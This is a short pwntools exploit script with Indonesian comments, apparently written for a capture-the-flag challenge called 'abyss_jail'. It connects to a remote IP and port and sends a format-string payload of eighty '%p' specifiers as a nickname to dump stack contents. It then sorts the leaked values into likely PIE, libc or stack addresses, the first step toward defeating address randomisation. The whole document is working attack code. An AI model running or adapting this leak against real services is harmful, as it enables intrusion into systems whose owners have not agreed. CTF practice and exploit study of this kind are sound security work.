from pwn import *

exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'info'

host = '178.128.24.96'
port = 342

io = remote(host, port)

log.info("Step 1: Deep Stack Recon Remote...")

# Kita maksimalkan payload format string mendekati batas 256 byte
payload = b".".join([b"%p"] * 80)
io.sendlineafter(b"nickname:\n", payload)

io.recvuntil(b"hello,\n")
leak_data = io.recvline().decode().strip().split('.')

print("\n--- HASIL DEEP DUMP STACK REMOTE ---")
for i, val in enumerate(leak_data):
    # Filter cerdas: panjang harus > 10 karakter agar tidak kena false positive
    if len(val) > 10 and (val.startswith('0x5') or val.startswith('0x6')):
        print(f"[{i+1}] \033[92m{val}\033[0m <--- POTENSI PIE LEAK")
    elif len(val) > 10 and val.startswith('0x7f'):
        print(f"[{i+1}] \033[93m{val}\033[0m <--- POTENSI LIBC / STACK")
    else:
        print(f"[{i+1}] {val}")
print("------------------------------------\n")

io.close()
